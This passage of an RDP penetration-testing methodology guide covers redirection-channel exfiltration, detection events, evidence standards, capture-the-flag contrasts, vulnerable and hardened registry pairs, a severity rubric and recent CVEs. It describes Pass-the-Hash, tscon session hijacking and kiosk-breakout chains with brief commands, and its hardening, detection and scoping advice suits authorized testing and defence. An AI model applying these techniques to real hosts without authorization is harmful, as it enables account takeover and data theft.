chrome and headers; treat any such reverse proxy as its own surface (auth
bypass, path handling) layered over the RDS tells above.

**Azure Virtual Desktop / Entra-joined.** When Phase 0 showed `PROTOCOL_RDSAAD`
(S0) or the connection broker is `*.wvd.microsoft.com`, you are against AVD —
no classic NTLM/PtH, the surface is the Entra token flow, conditional-access
posture, and session-host configuration, not the protocol.

### S7 — Redirection channels as data-exposure findings

RDP multiplexes virtual channels alongside the display, and several are
bidirectional data paths that *should* be disabled on hardened VDI, kiosk, and
published-app targets. Where they are not, each open channel is an exfiltration
(and infiltration) finding — the Phase 1 `+clipboard` / `/drive` flags are also
your test probes:

| Channel | Flag to test | Finding when it works |
|---|---|---|
| Clipboard (`CLIPRDR`) | `+clipboard` | Copy data out of / into a session that should be isolated |
| Drive (`RDPDR`, disk) | `/drive:x,/tmp` | File move both directions — the exfil/implant primitive |
| Printer / port / smartcard (`RDPDR`) | `/printer` `/serial` `/smartcard` | Device bridging into a segmented environment |
| RemoteApp (`RAIL`) + drive | published-app + `/drive` | **Kiosk breakout**: a file dialog in a single published app + a redirected drive is a path to a shell |

The server-side controls are the `fDisableClip`, `fDisableCdm` (drives),
`fDisableCcm` (COM ports), `fDisableLPT` (printers), `fDisableCpm`, and
`fDisableClip` GPO/registry values under
`HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services`. The finding is
"redirection policy not enforced on an isolation-critical host" — demonstrate
with a single benign canary (a marker string on the clipboard, one small text
file copied through `/drive` then deleted), never bulk data. On a RemoteApp
kiosk the demonstration is the breakout chain: published app → Open/Save dialog
→ redirected drive → `cmd`/`powershell`. This is the highest-impact redirection
finding and reads as "application allow-listing bypass," not "clipboard works."

### S8 — Detection and the blue/red seam (tunnelling and session takeover)

Phase 5's rdp2tcp and the EvilRDP/SharpRDP/PyRDP tooling turn a held session
into transport; a tester who frames findings for a defender needs to know what
they trip, and a red-teamer needs to know what is loud:

- **Session events.** Interactive RDP logon is **4624 logon type 10**;
  reconnect/disconnect of a session is **4778 / 4779** (with client name and
  address); `tscon`/shadow session-takeover shows as a session reconnect to a
  *different* user than logged it on — the Phase 3 hijack is loud in exactly
  this pairing. New-session + process spawned under `rdpclip.exe` / `tstheme` /
  `mstsc` lineage is the Sysmon tell for interactive takeover.
- **Tunnelling tells.** rdp2tcp/PyRDP register non-standard dynamic virtual
  channel names and push anomalous data volume over an otherwise
  display-dominated 3389 session; long-lived sessions with high upstream bytes,
  or a static virtual channel that is not in the normal `{CLIPRDR, RDPDR,
  RDPSND, RAIL, DRDYNVC}` set, are the network signature. Zeek's RDP analyzer
  and Suricata RDP rules surface the negotiation and channel metadata without
  decrypting the session.
- **Shadowing.** Consent-prompted shadow (Phase 3a) is visible to the user by
  design; no-consent shadow still writes the 4778/4779 trail and the `Shadow`
  policy read. There is no silent session-view — only an unmonitored one.

For the report: when you demonstrate a tunnelling or takeover technique, include
the defender's detection path ("this is observable as 4778 from an unexpected
client address") — it raises the finding's credibility and is often what moves
severity.

### S9 — Evidence standards per class

Match the proof to the finding, capture the minimum, clean up:

| Finding class | Evidence that proves it | Stop at |
|---|---|---|
| Pre-auth disclosure (S1/S2) | `rdp-ntlm-info` / `ssl-cert` output block; for an internet-facing NLA-off host, one `--nla-screenshot` of the logon screen | The screenshot — do not log in |
| Security-layer posture (S0) | `rdp-sec-check` / NetExec `(nla:...)` line showing the selected protocol | The negotiation readout |
| Pass-the-Hash (Phase 2) | One session screenshot: `whoami` + the mode used; redact the hash to first/last 4 | A single command, no data pull |
| Session hijack (Phase 3) | `query user` before → `tscon` → `whoami` after, one screenshot sequence showing the *different* identity | Proving the identity change |
| Redirection (S7) | A single canary: marker clipboard string, or one small file copied through `/drive` then deleted | The canary — no real data |
| MITM-possible (S4) | `PROTOCOL_RDP`-only readout, or a cert-trust gap; a pcap *excerpt* if MITM was authorized | Never store captured real credentials |
| Gateway/RDWeb (S6) | HTTP status map, NTLM-info block, enumeration timing delta — never a completed spray against live accounts | One valid-vs-invalid pair |

Universal rules: one connection per probe, never a session-count flood;
lockout-aware on every RDWeb/RDG/3389 spray; destroy test accounts, redirected
files, and any captured material; and when a finding is "this is *possible*"
(MITM, DoS), prove the *precondition* and stop — do not detonate it on a live
program.

### S10 — CTF notes (how this differs from a bounty)

RDP is a recurring CTF/lab pattern, and the classic boxes map onto the phases
above — with the constraints inverted:

- **The BlueKeep box** (unpatched 2008 R2 / 7, NLA off): Phase 4 + Metasploit
  `cve_2019_0708_bluekeep` is the intended path. In a CTF the crash-prone,
  DoS-risky exploit is fair game and loud scanning is free; in a bounty the same
  module is often out of scope precisely because it can blue-screen the target —
  demonstrate the *condition* (`rdp-vuln-ms12-020` / scanner module, never the
  exploit) and report.
- **The tscon privesc** (SYSTEM → a disconnected Administrator/Domain Admin
  session): Phase 3 `query user; tscon <id> /dest:console` is a staple
  local-privilege-escalation flag path. Identical technique in both worlds; the
  CTF difference is that the convenient disconnected admin session is *placed*
  for you, whereas in a real engagement finding one is the work.
- **PtH via Restricted Admin** (Phase 2): loot an NT hash from one box, `/pth`
  into the next. CTF ranges enable `DisableRestrictedAdmin=0` so it just works;
  real environments increasingly do not (S3), which is the whole finding.
- **Creds in a session / in a `.rdp` file / in the clipboard** (S7): CTFs love
  secrets left in a disconnected session or a saved `.rdp`. The same hunt is
  legitimate recon in an engagement, but the exfil discipline (canary, not bulk)
  is the difference.

The through-line: a CTF rewards detonating the technique; a bounty rewards
*proving the precondition and the impact while leaving the target intact*.
Every destructive step above (BlueKeep RCE, RDG DoS, a real spray) is a flag in
one context and a rules-of-engagement violation in the other.

### S11 — Current-year references (verified 2026-11-19)

- MSRC, CVE-2026-56190 (Windows RDP RCE) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-56190
- MSRC, CVE-2026-70033 (RD Gateway DoS) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70033
- Red Hat, CVE-2026-55827 (FreeRDP RemoteFX heap OOB write, fixed 3.27.1) — https://access.redhat.com/security/cve/cve-2026-55827
- Red Hat, CVE-2026-69159 (FreeRDP planar OOB read, fixed 3.29.0) — https://access.redhat.com/security/cve/cve-2026-69159
- SentinelOne vuln DB, CVE-2026-67306 / -45700 / -55192 / -91958 (FreeRDP client cluster) — https://www.sentinelone.com/vulnerability-database/cve-2026-67306/
- OSV, OESA-2026-1521 (FreeRDP client CVE batch, fixes 3.21.0–3.23.0) — https://osv.dev/vulnerability/OESA-2026-1521
- Microsoft, MS-RDPBCGR §2.2.1 (RDP Negotiation Request/Response, security-protocol constants) — https://learn.microsoft.com/openspecs/windows_protocols/ms-rdpbcgr/
- Microsoft, MS-NLMP (NTLM AV_PAIR / TargetInfo fields read by rdp-ntlm-info) — https://learn.microsoft.com/openspecs/windows_protocols/ms-nlmp/
- PyRDP (GoSecure) — RDP MITM / interception / honeypot — https://github.com/GoSecure/pyrdp
- Seth (SySS) — RDP MITM + NLA downgrade — https://github.com/SySS-Research/Seth
- Nmap NSE: rdp-ntlm-info, rdp-sec-check, rdp-enum-encryption, ssl-cert, http-ntlm-info — https://nmap.org/nsedoc/

*Supplement provenance: appended 2026-11-19 by model claude-opus-4-8. Current-year focus per brief; CVE-2026-56190 (CVSS 9.8, CWE-908, pre-auth, "Exploitation Less Likely," NLA-mitigation unproven, wormability unconfirmed) and CVE-2026-70033 (RD Gateway unauth DoS) confirmed via MSRC; FreeRDP 2026 client cluster (CVE-2026-55827/-45700/-67306/-69159/-55192/-91958/-109249/-22859) via Red Hat and SentinelOne advisories, severities to be gated on FreeRDP GitHub advisories before quoting; negotiation and NTLM-leak mechanics from MS-RDPBCGR/MS-NLMP. Older wormables (BlueKeep, MS12-020, BlueGate RDG) held to one-line historical context per the content-priority override. Preserves all prior content; adds pre-auth negotiation craft, the gateway/RDWeb perimeter, redirection data-exposure, MITM and rogue-server client-attack surface, blue/red detection framing, per-class evidence standards, and CTF contrasts.*

---

## Supplement — field-standard closeout (added 2026-12-03)

*Scope: the field-guide scaffolding the thin unit still lacked — the server-side
hardening posture read as attacker-visible VULNERABLE/SECURE config pairs, a
single consolidated noise/scope-discipline block (what NOT to do at volume), a
reporting template with an RDP severity rubric, one newly verified server-side
CVE, and the two closeouts a complete methodology ends on: a falsifiable-claims
coverage table and a verification-trail References list. Everything above is
preserved. Authorized-program discipline from the header governs all of it.*

### S12 — VULNERABLE / SECURE configuration pairs

RDP's "code-level" failure modes are configuration, not source: the bug lives in
a registry value or GPO, and every value is attacker-inferable from behaviour
(S0/S3). Each pair below is weak-config → what you observe → hardened-config.
Keys under `HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp`
(session-layer) and `HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services`
(policy) unless noted; verified against Microsoft Learn and Elastic's NLA rule.

**Security layer / NLA.** The single highest-signal pair — it decides whether the
pre-auth code path and logon screen are reachable at all (S0, Phase 4).

```
# VULNERABLE — NLA off, legacy RDP security negotiable: pre-auth surface open
#   ...\WinStations\RDP-Tcp\UserAuthentication = 0      (NLA not required)
#   ...\WinStations\RDP-Tcp\SecurityLayer      = 0      (RDP security: no server auth)
#   observe: rdp-sec-check shows PROTOCOL_RDP/PROTOCOL_SSL, NetExec (nla:False),
#            --nla-screenshot returns the logon screen unauthenticated
# SECURE — NLA mandatory, TLS-only, high encryption
#   ...\WinStations\RDP-Tcp\UserAuthentication = 1      (CredSSP/NLA required)
#   ...\WinStations\RDP-Tcp\SecurityLayer      = 2      (TLS/SSL only; 1 = negotiate)
#   ...\Control\Terminal Server\MinEncryptionLevel = 3  (High / FIPS)
#   observe: PROTOCOL_HYBRID only, (nla:True), pre-auth surface = NTLM CHALLENGE + cert
```

**Restricted Admin / Remote Credential Guard** (`HKLM\SYSTEM\CurrentControlSet\Control\Lsa`,
and the delegation side on the client). The `/pth` lane (Phase 2) lives or dies here:

```
# VULNERABLE — hash logon enabled, credentials deposited on interactive logon
#   ...\Lsa\DisableRestrictedAdmin = 0     (Restricted Admin logon allowed -> /pth works)
#   no Remote Credential Guard policy      (interactive admin logons cache in target LSASS)
#   observe: xfreerdp /pth succeeds; dumping LSASS on an owned box yields admin secrets
# SECURE — hash logon refused, credential never leaves the client
#   ...\Lsa\DisableRestrictedAdmin = 1     (reject Restricted Admin -> valid hash is useless here)
#   Remote Credential Guard enforced for administrative jump paths (mstsc /remoteGuard)
#   observe: /pth rejected at logon though the hash is valid; password logon still works
```

Note the real-world trade-off the pair hides: `DisableRestrictedAdmin=1` closes
the PtH lane but *re-enables* the LSASS credential deposit for any admin who then
logs on interactively — RCG is the setting that closes both. "Which one did they
pick" is the S3 dating tell.

**Redirection channels** on isolation-critical hosts (VDI, kiosk, published-app;
expands S7 into the hardened mirror):

```
# VULNERABLE — redirection left on where the session should be sealed
#   fDisableClip = 0 (clipboard)   fDisableCdm = 0 (drives)
#   fDisableCcm  = 0 (COM)         fDisableLPT = 0 (printers)   fDisableCpm = 0 (print-to-PDF)
#   observe: +clipboard round-trips a canary; /drive:x,/tmp maps; kiosk breakout via Save dialog
# SECURE — every bidirectional channel disabled by policy
#   fDisableClip = 1   fDisableCdm = 1   fDisableCcm = 1   fDisableLPT = 1   fDisableCpm = 1
#   observe: +clipboard / /drive silently no-op; the exfil and kiosk-breakout primitives are gone
```

**Shadow (remote control) policy** (expands S3a): `Shadow = 0` disables it; `1`
full-control-no-consent (the dangerous one); `2` full-control-with-consent; `3`
view-no-consent; `4` view-with-consent. Read it before claiming silent control —
a `0` means the AutoRDPwn/mstsc-shadow chain is off regardless of your rights.

### S13 — Noise and scope discipline (what NOT to do at volume)

Consolidates the lockout/one-connection notes scattered across Phases 0.5–6 and
S9 into one checklist, because the fastest way to end an RDP engagement is to be
loud. The destructive-step inventory from S10 is the companion.

- **Never spray without the lockout policy in hand.** RDWeb/RDG/3389 password
  attempts all count against AD lockout. Pull `net accounts` / the Default Domain
  Policy first; pair user↔password with `--no-bruteforce` (Phase 0.5); never brute
  one account. A spray that locks the help-desk queue is a rules-of-engagement
  violation, not a finding. `crowbar`/`hydra` (Phase 1) are lockout generators —
  reach for them last, if at all.
- **One connection per probe, not a session flood.** Each `nxc --screenshot`,
  each `xfreerdp` connect, each `--nla-screenshot` is a logged session
  (4624/4778, S8). Fingerprint once, record it, move on — do not loop a scanner
  over a range at `-T5`.
- **Do not detonate the wormables.** BlueKeep (CVE-2019-0708) and MS12-020/
  CVE-2012-0002 are memory-corruption RCEs that blue-screen the target as often
  as they land. Prove the *condition* (`rdp-vuln-ms12-020`, the Metasploit
  scanner check, the `PROTOCOL_RDP`-only readout) and stop. The exploit module is
  a CTF move, not a bounty move (S10).
- **Do not weaponise an availability bug.** The RD Gateway DoS (CVE-2026-70033)
  and the FreeRDP client crashes (S5) are *posture* findings — demonstrate the
  precondition (patch level, version) and report; detonating an outage on a live
  program is out of bounds.
- **Do not point your own client at an untrusted server casually.** Connecting
  your `xfreerdp` to an attacker-controlled or honeypot server is the S4/S5
  client-CVE surface turned against *you*. Pin your client version, know it is ≥
  the current FreeRDP floor, and treat "what does their server send my client" as
  a live question on red-team infra.
- **Canary, never bulk.** Redirection proof (S7) is one marker string or one
  small file, deleted after. MITM proof (S4) is the precondition or a pcap
  *excerpt* — never stored real credentials. Destroy test accounts, redirected
  files, and captured material on the way out.

### S14 — Reporting template and severity rubric

The report is the product; structure every RDP finding the same way.

1. **Title — impact and surface first.** "Unauthenticated session access via
   disconnected Domain Admin session (tscon, SYSTEM on JUMP01)" beats "RDP
   misconfig." Name the technique and the host role.
2. **Preconditions.** The exact gate: "SYSTEM on the host + one disconnected
   admin session," "valid NT hash + `DisableRestrictedAdmin=0`," "internet-facing
   3389 with NLA off." Minimal privilege, nothing exotic.
3. **PoC.** Copy-pasteable, one command per step, expected-vs-actual output. Use
   the Phase quick-reference lines; redact hashes to first/last 4.
4. **Evidence.** Per the S9 table — the minimum that proves it (negotiation
   readout, one screenshot sequence, one canary). Never more data than the proof
   needs; note cleanup done.
5. **Remediation.** Point at the S12 hardened pair (the exact registry/GPO value)
   and the defender's detection path (S8) — it signals root-cause understanding
   and often moves severity.

RDP severity rules of thumb (map to the program's rubric):

| Finding | Typical severity |
|---|---|
| Pre-auth RCE condition on internet-facing host (BlueKeep-era OS, or CVE-2026-56190 patch gap) | Critical |
| Session hijack / shadow to a different (privileged) identity — tscon, no-consent shadow | High–Critical |
| Pass-the-Hash GUI session via Restricted Admin | High |
| Unauth server-side auth bypass (RDSTLS, S15) on an exposed FreeRDP-server/broker | High |
| Redirection kiosk breakout (published app → dialog → drive → shell) | High |
| NLA off / legacy standard-RDP (MITM-able, no server auth) on exposed listener | Medium |
| Redirection channel open on an isolation host (clipboard/drive exfil) | Medium |
| Pre-auth host/domain/FQDN disclosure (`rdp-ntlm-info`, cert SAN) on internet listener | Low–Info |
| RD Gateway / RDWeb reachable with user-enumeration or NTLM-info leak | Low–Medium |

Cross-reference MITRE ATT&CK where the triager expects it: T1021.001 (Remote
Desktop Protocol), T1563.002 (RDP session hijacking), T1550.002 (Pass-the-Hash).

### S15 — One new verified server-side CVE (2026)

The S5 server-side table was thin (CVE-2026-56190 + the gateway DoS). One
addition verified since the v1.1 refresh, directly tied to the `PROTOCOL_RDSTLS`
row in S0:

| CVE | Class | Auth | Notes |
|---|---|---|---|
| **CVE-2026-73241** | RDSTLS handshake auth bypass via PDU-type confusion (CWE-1287) in **FreeRDP acting as a server** | **Unauth** (pre-auth), network, CVSS 7.5 *(Red Hat preliminary)* | Sending a Capabilities PDU where the server expects an Authentication Request PDU makes the server authenticate the session without validating credentials → unauthorized session access. Relevant wherever FreeRDP's server/broker speaks RDSTLS (the `0x4` layer in S0). **CVE-2026-72746 is a rejected duplicate of this ID** — cite 73241. Gate severity on the FreeRDP GHSA before quoting; fixed-version and affected-range to confirm against the upstream advisory, not an aggregator. |

This does not change the Windows-RDP server picture (CVE-2026-56190 remains the
headline there, still with no publicly established NLA mitigation — S5). It does
mean an exposed *FreeRDP-based* RDP front end (some brokers, VDI gateways, and
honeypots run FreeRDP server) carries an unauth bypass of its own. Client-side,
the FreeRDP floor keeps moving inside the 3.32.x series past the ≥ 3.32.0 line in
S5 — always fingerprint the live client/server version and check the FreeRDP
GitHub security advisories rather than trusting a distro package string.

### S16 — Coverage closeout: falsifiable claims

Know when you are done and be able to defend it. Frame coverage as claims you
actively tried to *disprove*: a claim you attacked and could not break is
evidence; a ticked checklist is not. Record the method, the probe, the result,
and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The listener exposes a pre-auth code path | `selectedProtocol` is HYBRID-only (NLA on, S0); pre-auth surface is NTLM CHALLENGE + cert, nothing more |
| An unauthenticated probe reads host/domain identity | `rdp-ntlm-info` and `ssl-cert` return nothing beyond a generic/self-signed cert (S1/S2) — rare; usually this claim *holds* as a low-sev line |
| A valid NT hash alone yields a GUI session | `/pth` is rejected at logon though the hash is valid — `DisableRestrictedAdmin=1` / RCG (Phase 2, S3) |
| A disconnected/active session is hijackable without creds | no foreign disconnected sessions exist, or you never reach SYSTEM on the host (Phase 3) |
| A segmented session leaks data over a redirection channel | every tested channel no-ops — `fDisableClip/Cdm/Ccm/LPT/Cpm = 1` (S7/S12) |
| The server can be impersonated (MITM) | `selectedProtocol` is TLS/HYBRID with a trusted CA-issued cert and no downgrade path (S4) |
| The gateway/web tier enumerates users or leaks domain intel | RDWeb/RDG give uniform responses and no NTLM-over-HTTP CHALLENGE (S6) |
| The target is missing the current-year RCE patch | `Product_Version`/build (S1) maps to a build *after* the CVE-2026-56190 fix (2026-07-14 cumulative) |

The claims you can rarely close from outside: a *patched* build still having an
unknown pre-auth bug (CVE-2026-56190 was "Exploitation Less Likely," not
impossible — track the advisory), and whether a `PROTOCOL_RDP`-only box is
actually BlueKeep-reachable without detonating the exploit. Name these as
residual risk gated on patch level, not as confirmed exposure.

## References

Primary sources consulted for this supplement (verified 2026-12-03); the
v1.1 current-year trail remains at S11 above.

- MSRC / Tenable, CVE-2026-56190 (Windows RDP RCE; CWE-908, CVSS 9.8, pub 2026-07-14, "Exploitation Less Likely"; primary description carries no NLA-disabled condition) — https://www.tenable.com/cve/CVE-2026-56190 · https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-56190
- Red Hat, CVE-2026-73241 (FreeRDP server-side RDSTLS auth bypass, CWE-1287, CVSS 7.5 preliminary; CVE-2026-72746 rejected as its duplicate) — https://access.redhat.com/security/cve/cve-2026-73241
- FreeRDP GitHub security advisories (authoritative severity / fixed-version gate for all client and server CVEs) — https://github.com/FreeRDP/FreeRDP/security/advisories
- Microsoft Learn, Terminal Services `SecurityLayer` values (0 RDP / 1 negotiate / 2 TLS) — https://learn.microsoft.com/windows-hardware/customize/desktop/unattend/microsoft-windows-terminalservices-rdp-winstationextensions-securitylayer
- Elastic Security, "Network-Level Authentication (NLA) Disabled" (RDP-Tcp `UserAuthentication` registry semantics) — https://www.elastic.co/guide/en/security/current/network-level-authentication-nla-disabled.html
- Microsoft Learn, "Securing remote connections" (Restricted Admin / Remote Credential Guard; `DisableRestrictedAdmin`) — https://learn.microsoft.com/windows-server/remote/remote-desktop-services/
- MITRE ATT&CK, T1021.001 (RDP), T1563.002 (RDP session hijacking), T1550.002 (Pass-the-Hash) — https://attack.mitre.org/techniques/T1021/001/

*Supplement provenance: appended 2026-12-03 by model claude-opus-4-8. Additions-only — no prior section, table, command block, or field note was altered. New material: VULNERABLE/SECURE registry-config pairs (NLA/SecurityLayer verified via Microsoft Learn + Elastic; Restricted Admin/RCG, redirection, and Shadow values carried from the file's own corpus-grounded prose into pair form), consolidated noise/scope discipline, reporting template + RDP severity rubric, one verified server-side CVE (CVE-2026-73241, with CVE-2026-72746 confirmed as its rejected duplicate), falsifiable-claims coverage closeout, and this References trail. Verification note: the v1.1 claim that CVE-2026-56190's NLA mitigation is unproven was re-checked against the Tenable/MSRC primary description and confirmed correct — left intact rather than "corrected." FreeRDP client/server fixed-version numbers deliberately not quoted; gated on the upstream GHSA per the file's standing rule.*
